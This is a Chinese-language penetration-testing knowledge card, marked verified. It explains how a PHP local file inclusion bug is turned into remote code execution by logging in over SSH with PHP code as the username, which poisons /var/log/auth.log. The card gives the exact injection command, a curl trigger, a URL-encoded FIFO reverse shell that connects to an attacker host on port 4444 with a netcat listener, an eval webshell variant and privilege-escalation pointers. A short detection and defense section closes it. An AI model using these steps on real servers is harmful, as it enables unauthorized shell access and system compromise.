---
id: web-php-file-inclusion-auth-log-ssh-username-poisoning-rce
title: LFI 包含 /var/log/auth.log：把 PHP 代码作为 SSH 登录用户名发过去，sshd 在 Invalid user 日志中落盘后 include 执行 getshell
type: scenario
domain: web
path: web/php/file-inclusion
technique: lfi-auth-log-ssh-username-poisoning-rce
tags:
- php
- lfi
- file-inclusion
- log-poisoning
- auth-log
- sshd
- webshell
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1403
  verified_at: '2026-12-20T02:41:43+08:00'
  notes: 已对照原文及 28 张截图核对：LFI-JHADDIX 867 条、/var/log/auth.log 302 但响应体带约 9KB sshd 日志、ssh '<?php system(['cmd']);?>'@TARGET 用户名注入、cmd 参数回显执行、nc 无 -e 时 mknod backpipe FIFO 反弹与 pty 升级均与原文/截图一致；验证时修正了反弹 shell cmd 的 URL 编码笔误（bash 路径应为 %2fbin%2fbash）。未实际复现。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-auth-log-ssh-username-poisoning-rce/
draft: false
kb_aliases:
- auth.log 日志包含
- SSH 用户名日志投毒
- sshd Invalid user 日志注入
- LFI 包含 /var/log/auth.log
- ssh 用户名注入 PHP
- auth.log getshell
- LFI-JHADDIX 发现 auth.log
---

## 一句话结论

当网站存在 PHP 本地文件包含（如 `?file=about.php`）且可包含 `/var/log/auth.log` 时，攻击者用 `ssh '<?php system($_GET['cmd']);?>'@TARGET` 触发一次失败登录——sshd 会把不存在的用户名原样写进 auth.log 的 `Invalid user ... from ...` 行；随后请求 `?file=/var/log/auth.log&cmd=<url编码命令>`，PHP 把日志当模板解析，执行其中的 `<?php system($_GET[cmd]);?>`，命令以 Web 用户身份执行，得到 RCE/getshell。注意 shell 单引号拼接会去掉内层引号，使用户名里的 PHP 代码不含引号，靠 `$_GET[cmd]` 裸字键写法即可工作。

## 原理

- **LFI 与 include**：页面把 `?file=about.php` 直接交给 `include`（about us 链接即为线索）。被 include 的文件中 `<?php ... ?>` 会被执行；日志文件虽是文本，被 include 时同样按 PHP 模板解析。
- **为什么选 auth.log**：Debian/Ubuntu 系 sshd 把每次失败登录记录为 `/var/log/auth.log` 中的 `Invalid user <用户名> from <ip> port <port> ssh2`。用户名完全由攻击者控制且被原样记录（不转义、不截断，空格等字符也保留），无需先发 HTTP 请求、也不依赖 Web 服务器的访问日志格式。
- **前提探测**：(1) 发现 LFI 入口（about us 链接暴露 `?file=about.php`）；(2) 用 LFI 字典（LFI-JHADDIX.txt，Burp Intruder Sniper，867 条）枚举可包含文件：`/var/log/lastlog`、`/var/log/wtmp`、`/var/log/auth.log`、`/var/run/utmp` 等返回异常长度；其中 `?file=/var/log/auth.log` 返回 302 跳转 index.php 但响应体仍带 9 kB 日志内容（include 已发生，只是响应头重定向），加 `&cmd=ls` 后返回 200；(3) 日志中能看到自己此前 ssh 尝试的 sshd 报错（Did not receive identification string / Protocol major versions differ / Invalid user ...），确认 auth.log 可读且实时记录登录用户名。
- **注入**：任何触发 sshd 失败登录的动作都会写日志，`ssh <用户名>@TARGET` 最简单。为把 PHP 代码放进用户名又不被 shell 吃掉特殊字符，利用相邻单引号拼接：`'<?php system($_GET['cmd']);?>'` 在 shell 中求值为 `<?php system($_GET[cmd]);?>`（内层引号被去掉），实际发送的用户名不含引号；PHP 旧版本对 `$_GET[cmd]` 裸字键按字符串 `'cmd'` 处理（仅 E_NOTICE），因此能取到请求参数。日志行中的空格也不影响 PHP 解析。
- **执行**：此后只要请求 `file=/var/log/auth.log` 并带 `cmd=...`，include 就会执行日志中的 PHP 代码，`system($_GET[cmd])` 把 cmd 参数交给 shell，在 Web 用户（如 www-data）上下文执行任意命令。
- **为什么 302 不是失败**：应用对响应做了跳转，但响应体仍包含 include 输出；抓包看响应体（或带 cmd 参数后返回 200）即可确认包含成功。

## 触发条件

- PHP 应用存在本地文件包含且不限制目录（或路径穿越可达 /var/log），并且可包含非 .php 后缀文件；
- 目标运行 sshd（OpenSSH），auth.log 由 rsyslog 写入且 Web 用户可读（默认 0640 root:adm，需 Web 用户在 adm 组或权限配置不当；RHEL 系为 /var/log/secure）；
- 无 `open_basedir` 拦截 /var/log；
- 攻击者能向目标 TCP 22 发起连接（登录失败即可，无需有效凭据）。

## 利用步骤

1. 发现 LFI：点击 about us 得到 `?file=about.php`（或其它线索），确认 file 参数交给 include。
2. 字典爆破：Burp Intruder Sniper 对 file 参数加载 LFI-JHADDIX.txt（867 条），关注长度/状态异常——`/var/log/lastlog`、`/var/log/wtmp`、`/var/log/auth.log`(302)、`/var/run/utmp`。直接请求 auth.log 虽 302，也抓包看响应体是否含 sshd 日志。
3. 验证可控：`ssh <随便一个名字>@TARGET`，再重新请求 `?file=/var/log/auth.log`，确认新增该用户名的 Invalid user 记录。
4. 投毒：`ssh '<?php system($_GET['cmd']);?>'@TARGET`（密码任意输，失败即可）；再读 auth.log 可见 `Invalid user <?php system($_GET[cmd]);?> from ...`。
5. 触发执行：`?file=/var/log/auth.log&cmd=id`（cmd 需 URL 编码：空格 `+`、`&` `%26`、`<` `%3c`、`|` `%7c`、`/` `%2f`、`;` `%3b`）。也可用 `curl -is "http://TARGET/?file=/var/log/auth.log&cmd=<urlencoded>"`。
6. 反弹 shell：目标 nc 不支持 `-e` 时用 FIFO 桥接（见关联卡）——`cmd=mknod+backpipe+p+%26%26+nc+ATTACKER+4444+0%3cbackpipe+%7c+%2fbin%2fbash+1%3ebackpipe` 一类编码，攻击端 `nc -nlvp 4444` 监听；进 shell 后 `python -c "import pty;pty.spawn('/bin/bash')"` 升级 TTY。

## PoC

```bash
# 4) 投毒：ssh 用户名里塞 PHP 代码（外层单引号让内层引号被 shell 去掉）
ssh '<?php system($_GET['cmd']);?>'@TARGET     # 密码任意输，登录失败即写入 auth.log

# 5) 触发：include auth.log，cmd 参数经 system() 执行
curl -is 'http://TARGET/?file=/var/log/auth.log&cmd=id'

# 6) 目标 nc 无 -e 时的 FIFO 反弹（cmd 参数 URL 编码后发送）：
# mknod backpipe p && nc ATTACKER 4444 0<backpipe | /bin/bash 1>backpipe
nc -nlvp 4444                                   # 攻击端先监听
```

投毒后 auth.log 中的日志形态（示意）：

```text
... sshd[...]: Invalid user <?php system($_GET[cmd]);?> from ATTACKER port ... ssh2
```

## 变体与关联

- 同族日志投毒卡（不同日志源/注入通道）：[[web-php-file-inclusion-access-log-poisoning-webshell]]（Web access.log，User-Agent/请求行投毒）、[[web-php-file-inclusion-apache-error-log-request-path-poisoning]]（Apache error.log 请求路径）、[[web-php-file-inclusion-smtp-mail-log-poisoning-rcpt-to-webshell]]（mail.log RCPT TO）、[[web-php-file-inclusion-session-poisoning-sess-file]]（session 文件）。本卡为 sshd auth.log 的 SSH 用户名通道。
- 用户名写法变体：`<?php @eval($_GET[jlzj]);?>` 等短代码同样可行（需无引号）；也可注入 `<?=` 短标签（取决于 short_open_tag）；若用户名有长度限制可多次登录或改用其他通道。
- 触发与回显：GET 的 cmd 必须 URL 编码；仅接受 POST 时改 POST 传参；无回显时可用 curl 或盲打（sleep/写文件到 Web 目录）。
- 提权衔接：Web 用户拿 shell 后先 `sudo -l` 找可用 sudo 程序/脚本；同类“sudo 运行脚本 + 输入拼进 shell”命令注入手法见 [[pentest-privilege-escalation-sudo-python-seed-command-injection]]。
- 边界：`open_basedir` 限制、Web 用户对 auth.log 无读权限、sshd 未开启、日志路径不同（/var/log/secure）时需改目标；`disable_functions` 禁用 system 时换 assert/eval/反引号等；应用 include 前过滤了 `..`/`/var` 时需绕过或换日志源。

## 检测与防御

- 检测：Web 访问日志出现 `file=/var/log/auth.log` 或 `/var/log/secure`（含 ../ 穿越到 /var/log 的请求）；auth.log 中出现含 `<?php`、`${`、反引号等特殊字符的 Invalid user 用户名；同一来源高频 `?file=...&cmd=` 请求。
- 防御：include 使用白名单（仅允许已知页面名）并拒绝路径穿越与空字节；`open_basedir` 限制到 Web 根；Web 进程无读取 auth.log 权限；`disable_functions` 关闭 system/exec/shell_exec 等；核心是消除 LFI。
